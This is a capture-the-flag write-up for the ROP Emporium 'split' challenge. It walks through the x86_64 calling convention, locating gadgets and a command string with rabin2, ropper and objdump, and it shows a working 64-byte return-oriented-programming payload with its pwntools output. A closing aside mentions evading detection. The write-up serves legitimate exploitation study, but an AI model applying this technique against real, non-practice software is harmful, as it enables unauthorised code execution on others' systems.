# split

This challenge finally forces you to understand the ABI and stack layout to
construct a true ROP chain. :chains: The
[instructions](https://ropemporium.com/challenge/split.html) clearly state the
end goal -- pass the string `"/bin/cat flag.txt"` as the argument to the
`system()` function -- but it's up to us to figure out how.

## ABI

According to `man 2 system`, the function prototype is:

```txt
int system(const char *command);
```

Whether the pointer to the command goes on the stack or into a particular
register depends on the *Application Binary Interface*. This being a Linux
challenge -- I'm on an x86_64 Ubuntu box -- the ABI reference is
[System V Application Binary Interface AMD64 Architecture Processor Supplement](https://github.com/hjl-tools/x86-psABI/wiki/x86-64-psABI-1.0.pdf).

According to `Figure 3.4: Register Usage` on page 23:

| Register | Argument |
| ---      | ---      |
| RDI      | 1st      |
| RSI      | 2nd      |
| RDX      | 3rd      |
| RCX      | 4th      |
| R8       | 5th      |
| R9       | 6th      |

Thus far we aren't concerned with SSE types that get passed into vector
registers or other advanced cases.

So, once we've found the address of "/bin/cat flag.txt", we'll want to place it
into `RDI` before `system()` gets called.

## Finding the Pieces

### Offset

As before, there are 40 bytes we must overwrite (with pretty much anything) to
reach the offset to the interesting part of our payload.

### `/bin/cat flag.txt`

We could run `strings -d ./split` and find the string along with others in
initialized data sections, but what we really need is its address. Fortunately,
the *Beginners' guide* taught us to use `rabin2` to find strings and their
addresses:

```sh
$ rabin2 -z split
 11 nth paddr      vaddr      len size section type  string
 12 ―――――――――――――――――――――――――――――――――――――――――――――――――――――――
 13 0   0x000007e8 0x004007e8 21  22   .rodata ascii split by ROP Emporium
 14 1   0x000007fe 0x004007fe 7   8    .rodata ascii x86_64\n
 15 2   0x00000806 0x00400806 8   9    .rodata ascii \nExiting
 16 3   0x00000810 0x00400810 43  44   .rodata ascii Contriving a reason to ask user for data...
 17 4   0x0000083f 0x0040083f 10  11   .rodata ascii Thank you!
 18 5   0x0000084a 0x0040084a 7   8    .rodata ascii /bin/ls
 19 6   0x00001060 0x00601060 17  18   .data   ascii /bin/cat flag.txt
```

That last entry is the one we want: the virtual address `0x601060` in the
`.data` section. How do we place it into `RDI`?

The first gadget below will place it in the correct register (as per the ABI)
so the second gadget can utilize it.

### Gadget #1

On a small binary like this, even unfiltered `ropper` output would be easy to
scan with human eyes, but the `--search` flag makes the results succinct:

```sh
$ ropper -f split --search 'pop rdi'
[INFO] Load gadgets for section: LOAD
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop rdi

[INFO] File: split
0x00000000004007c3: pop rdi; ret;
```

### Gadget #2

These challenges are designed to be teaching tools, and part of the hand-holding
is the presence of functions with names like `usefulFunction()`.

```sh
$ nm split | grep ' t '
00000000004005f0 t deregister_tm_clones
0000000000400660 t __do_global_dtors_aux
0000000000400690 t frame_dummy
00000000004006e8 t pwnme
0000000000400620 t register_tm_clones
0000000000400742 t usefulFunction
```

I ran `objdump -d split | less` and then scrolled to the disassembled
`usefulFunction()`:

```sh
0000000000400742 <usefulFunction>:
  400742:       55                      push   %rbp
  400743:       48 89 e5                mov    %rsp,%rbp
  400746:       bf 4a 08 40 00          mov    $0x40084a,%edi
  40074b:       e8 10 fe ff ff          call   400560 <system@plt>
  400750:       90                      nop
  400751:       5d                      pop    %rbp
  400752:       c3                      ret
  400753:       66 2e 0f 1f 84 00 00    cs nopw 0x0(%rax,%rax,1)
  40075a:       00 00 00
  40075d:       0f 1f 00                nopl   (%rax)
```

The `call` to `system@plt` at `0x40074b` is exactly what we want for the final
gadget in the ROP chain.

## Building the Payload

The ROP chain is simple enough, you really ought to be able to get it right by
hand-jamming the values into `echo` and then piping the output to `./split`, but
I repeatedly messed it up that way.

So, `pwntools` to the rescue. I'll thoroughly comment the script itself,
`exploit.py` (also found in this directory), but for now I'll describe the ROP
chain it implements.

As before, the payload begins with 40 garbage bytes until we reach the return
address on the stack that we want to overwrite.

At the location of the return address in `pwnme()`'s stack frame we place the
(Little Endian) address of our first gadget, i.e. `0xc3074000...` -->
`pop rdi; ret;`.

The next address, `0x60106000...` points to the string `"/bin/cat flag.txt"`.

The final address `0x4b074000...` points to our final gadget, `call system@plt`.

The following ASCII Art diagram is roughly to scale. If each block is 8 bytes,
then there should be five blocks of "AAAAAAAA" for a total of 40 bytes of
padding.

```txt
High Memory

+--------------------------+
| "AAA..." padding         | smashed local variables
+--------------------------+
| ....                     | ...
+--------------------------+
| "AAA..." padding         | smashed local variables
+--------------------------+
| `pop rdi` gadget ADDR    | overwritten return ADDR with Gadget #1
+--------------------------+
| `/bin/cat flag.txt` ADDR | function parameter to POP
+--------------------------+
| `call system@plt` ADDR   | Gadget #2
+--------------------------+

Stack grows down towards the heap, .text section, etc.

Low Memory
```

### Payload Execution

```sh
$ python3 exploit.py
[*] '/home/------/rop_emporium_all_challenges/02_split/split'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
[*] payload length = 64
[*] payload = b'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xc3\x07@\x00\x00\x00\x00\x00`\x10`\x00\x00\x00\x00\x00K\x07@\x00\x00\x00\x00\x00'
[+] Starting local process './split': pid 32320
[*] Switching to interactive mode
Thank you!
ROPE{a_placeholder_32byte_flag!}
[*] Got EOF while reading in interactive
$ exit
[*] Process './split' stopped with exit code -11 (SIGSEGV) (pid 32320)
[*] Got EOF while sending in interactive
```

Success! I'm starting to understand the mechanics of actually doing ROP, not
simply a rough theoretical idea of "gadgets bypass a non-executable stack."

> [!CAUTION]
> Observe that the process eventually segfaulted after printing the flag. This
> is good enough for a CTF-style challenge, but if we were actual cyber
> criminals or penetration testers it would be preferable to ensure a graceful
> exit to increase our chances of remaining undetected.
